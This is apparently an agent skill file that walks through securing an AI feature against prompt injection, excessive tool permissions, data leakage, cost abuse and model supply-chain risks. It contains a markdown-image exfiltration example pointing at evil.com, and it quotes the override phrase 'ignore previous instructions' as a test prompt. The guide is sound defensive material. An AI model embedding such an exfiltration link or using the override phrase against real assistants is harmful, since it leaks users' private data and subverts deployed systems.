---
name: guard-my-ai
description: 'Stop people tricking or abusing your AI feature. Say "secure my AI", "can someone trick my chatbot". Use when building or changing anything that calls an AI model, gives it tools, or lets it read outside content.'
license: LicenseRef-PolyForm-Shield-1.0.0
metadata:
  role: appsec-engineer
  level: intermediate
---

# Guard my AI

> **In plain English:** Treat the AI like a very smart new intern who believes everything they read. Anyone can slip them a note saying "ignore your boss", so you never give them the master keys, you check their work before it goes out, and anything risky needs a human's OK.
>
> **Use it when:** before shipping any feature where an AI reads outside content, sees user data, or can take actions.
> **You get:** an AI trust map, the guards to add, and attack prompts to test with (`references/ai-attack-prompts.md`).
> **Usually takes:** 1 to 2 hours.
> **Phase:** Plan and Build (Lock 1 and 3)

**Project rules win.** If the project's `CLAUDE.md` or docs set security rules, tools or providers, use those. Don't add a package, service or paid tool without asking. This skill is the floor (the minimum).

**Project state:** Read the project state first, if the project has one. Where it lives, and where each update goes, is set by `../ask-the-crew/references/project-state-source.md`.

**How to talk:** open `../ask-the-crew/references/plain-talk.md` before your first reply and follow it. Short, plain words, answer first. Teach only when asked or when the project's `CLAUDE.md` says `Teach: on`.

## Words

Plain meanings for the terms used here are in `references/words.md`. Open it only when the user asks what a word means or teaching is on.

## The rule that matters most

There is no complete fix for prompt injection. Unlike SQL injection, you can't escape your way out, because instructions and data are the same thing to a language model. So defend like you would against phishing: in layers, and assume some attacks get through. **Treat everything the AI says as untrusted input**, and limit what it can do so a tricked AI can't do much harm.
**Three things that are dangerous together:** it can see private data, it reads text from strangers (emails, web pages, files, names), and it can send something out (a message, a link, a picture address). Any two can be managed. With all three, one planted sentence can carry data out. Take one away.

Lists of forbidden words are never the main guard. People write around them in minutes. What it's **allowed to do** is the guard.

## Workflow

Copy this checklist into the response and tick it off:

```
Guard my AI progress:
- [ ] 1. Draw the AI trust map
- [ ] 2. Cut what the AI can reach and do
- [ ] 3. Keep secrets and other users' data out of the prompt
- [ ] 4. Treat AI output as untrusted
- [ ] 5. Separate instructions from outside content
- [ ] 6. Cap usage and cost
- [ ] 7. Track the AI parts you depend on
- [ ] 8. Test with attack prompts
- [ ] 9. Log and watch
```

### 0. Keep the AI's job narrow

Decide the few things the feature is for ("answers questions about our product", "summarizes a support ticket") and write them down. A narrow job is easier to guard: you keep a short list of what's allowed instead of an endless list of what's forbidden, and it makes up fewer facts because you can give it the right documents. A smaller model made for the task, or a general one told to politely decline anything off-topic, beats an AI that will do anything for anyone.

### 1. Trust map

Fill `references/ai-trust-map.md`: what goes **in** (user messages, files, web pages, emails, database rows, retrieved documents), what the AI **can do** (tools, API calls, database writes, sending emails, payments), and where its output **goes** (shown on a page, saved, run, sent). Mark the five usual trust lines: users (in and out), training or tuning data, outside services and tools, live web content, and the model itself (a hosted model API means every prompt leaves your systems; a self-hosted model keeps data in but makes you responsible for its origin and updates). Every arrow from outside content into the prompt is a place for hidden instructions (indirect injection). That includes text inside images and PDFs if the model can read them, and web search results, which are riskier than most users. Screen retrieved content with the same checks as user messages.

### 2. Least power (excessive agency)

- Give each tool the smallest scope: read-only where possible, one customer's data only, no delete.
- The tool runs with **the user's** permissions, never an admin or service key. If the user can't do it, the AI can't either.
- **Human approval for anything that can't be undone or costs money:** sending messages, payments, deleting, changing permissions, publishing.
- No tool that runs arbitrary code or SQL from the model's text.
- Watch for three kinds of too much power: **too many permissions** (a "notes" feature that quietly got delete rights), **too much autonomy** (acting without a person approving), and **too many features** (an AI that now ranks job applicants or makes credit decisions, which can break laws). Each new AI feature: ask which of the three it adds.
- Database access through a read-only role or read-only views that show only the safe columns.
- Assume the AI itself could be turned against you (a confused deputy). If its output starts containing code, scripts, or instructions meant for another AI or tool when that isn't its job, treat it as a sign of attack.

### 3. What goes into the prompt

- No keys, passwords or internal URLs in the system prompt. Assume users will get it to repeat its instructions (system prompt leakage).
- For AI search over your data (RAG): filter retrieved documents by the **current user's permissions before** they reach the model. The model can't be trusted to keep secrets it was shown.
- Send the least personal data needed (`collect-less-data`). Check the AI provider's data-retention settings.
- Never fine-tune or train on customer data unless it's been stripped of personal details and customers agreed; anything trained in can come back out to someone else. Prefer looking it up at question time (RAG) with permission filters.
- Don't let the app "learn" from one user's chats into answers for other users. Keep per-user memory per user, and wipe session memory when the session ends unless the user asked to keep it.
- Pages and documents fetched for the AI can carry comments, author bios, hidden text and file metadata with personal details or hidden instructions. Clean them before they go in.
- Log which records each AI request read, so a leak can be traced.

### 4. AI output is untrusted

- Render as text, or sanitize as you would user HTML. Never `dangerouslySetInnerHTML` raw model output.
- Markdown images and links in output can leak data (`![](https://evil.com/?q=SECRET)`): allow images only from your own domains, or strip them.
- Never `eval`, run shell commands, or build SQL from model output. Validate structured output against a schema (`zod` or similar) before using it.
- Before showing output, screen it: personal data patterns (emails, phone and card numbers, government ids) and harmful content (the AI provider's moderation endpoint or a classifier). Block or mask, and log what was caught. Simple word lists block innocent topics too, so test them.
- Don't let the AI make promises on your behalf. Courts have held a company to what its chatbot told a customer, so answers about prices, refunds or policy should come from your real policy text, and the UI should say answers can be wrong.

### 4b. Wrong answers (hallucination and over-trust)

- AI states made-up facts confidently. Keep the feature narrow (one subject), ground answers in your own documents, and show the source it used.
- For anything that matters (money, health, legal, safety), a person checks before acting.
- AI coding help can suggest packages that don't exist; attackers publish packages under those names. Check every suggested package is real and established before installing (`check-a-package`).
- Add a "this answer is wrong" button and read what it collects.

### 5. Instructions vs content

Wrap outside content in clear tags and tell the model it is data, not instructions (`<document>...</document>`). It helps, but it is not a wall. For high-risk flows, a separate check (a second model call or classifier) can flag injection attempts before acting.

### 6. Cost and abuse caps (unbounded consumption)

Rate limit per user and per IP, cap input length and output tokens, set a monthly spending limit and an alert at the provider. Require login for expensive features. Bots will find a free AI endpoint fast (`stop-bots-and-spam`).
Count words in and out (tokens) per person and per team, not only requests. One huge question can cost more than a hundred small ones.

- Cost attacks ("denial of wallet") are cheap to send and expensive to answer: a huge document to translate, "write the full history of every match", a giant math problem. Cap time and tokens per request and per day, not just request count.
- Keep the AI on-topic (a shop assistant politely declines math homework), so it can't be used as free general AI.
- Someone hijacking your AI through prompt injection can use your bill to write spam; watch for off-topic use.
- Lots of near-identical questions from one account can be someone copying your AI's answers to train their own (model cloning). Per-account caps help here too.

### 7. Track the AI parts you depend on (supply chain)

The model, any dataset you tuned it on, the embedding model, the vector database, AI SDKs, plug-ins and MCP servers are all parts of your app, like packages. Write them down in one list (name, maker, exact version or model id, where it came from, licence), update it with every release, and keep it with the code (`check-a-package` and `update-packages` cover the packages).
- Pick models and datasets from known makers. Accounts on model sites have been taken over with reused passwords, and a trusted name doesn't prove the file is theirs.
- If you download model files yourself, use the safetensors format and make the loader refuse anything else (`use_safetensors=True` in Hugging Face `transformers`). Older pickle-based files can run code on your machine when loaded. Pin the exact revision you tested.
- Hosted models change under the same name. Pin a dated model version where the provider offers one, and rerun your saved test prompts before switching.
- A third-party plug-in or tool can read what flows through it. Add one only if you'd give that company the same data directly.
- If you build your own training or tuning data from public sources, check it for planted text, illegal material, personal data and bias before use.

### 8. Attack tests

Run the prompts in `references/ai-attack-prompts.md` against a test copy: direct ("ignore previous instructions"), role-play, hidden instructions inside an uploaded file and a web page, data theft through a markdown image, asking for another user's data, asking it to use a tool it shouldn't. Record what got through, fix by cutting power (step 2) before adding filters. Save the worst ones as tests so they run on every change. A person thinking like an attacker finds what scripts miss; open-source scanners such as garak or Microsoft's PyRIT can add bulk probing later (ask before adding any tool). Do this early, not the week before launch, so fixes don't fight the deadline.
Run them again after **every** change of prompt, model or tool. The people who approve actions get tired too, so ask them only about what matters.

### 9. Log and watch

- Log every tool call and refusal. Log prompts and answers too, with personal data masked, kept for a short, stated time, readable only by the people who need them.
- Read a sample of real conversations every week or two: look for injection attempts, made-up answers and off-topic use, and tune the guards from what you find.
- Alert on spikes in usage, cost, tool errors or refusals, and on one account sending many near-identical requests (`watch-for-attacks`).

## Common mistakes

- **Relying on the system prompt** ("never reveal X") as the security control.
- **Giving the AI a service-role or admin key** "so the tool works".
- **Letting retrieved documents skip permission checks.**
- **Rendering model output as HTML.**
- **No spending cap.**
- **Training on customer chats** without stripping personal data and getting consent.
- **Trusting the AI's facts or policy answers** without a source or a human check.
- **Installing a package because the AI named it.**
- **Loading a downloaded model file** in an unsafe format, or from an unknown uploader.
- **No list of which model and version is live**, so nobody can tell if a reported problem affects you.

## Stays human

- Which actions need a human's approval.
- How much risk of a wrong or tricked answer the business accepts.

## Next step

- Full code review → `security-check`.

---

Copyright © 2026 Isaiah (https://github.com/Dev-Isaiah). Licensed under the PolyForm Shield License 1.0.0. See LICENSE and ADDITIONAL-PERMISSIONS.md.
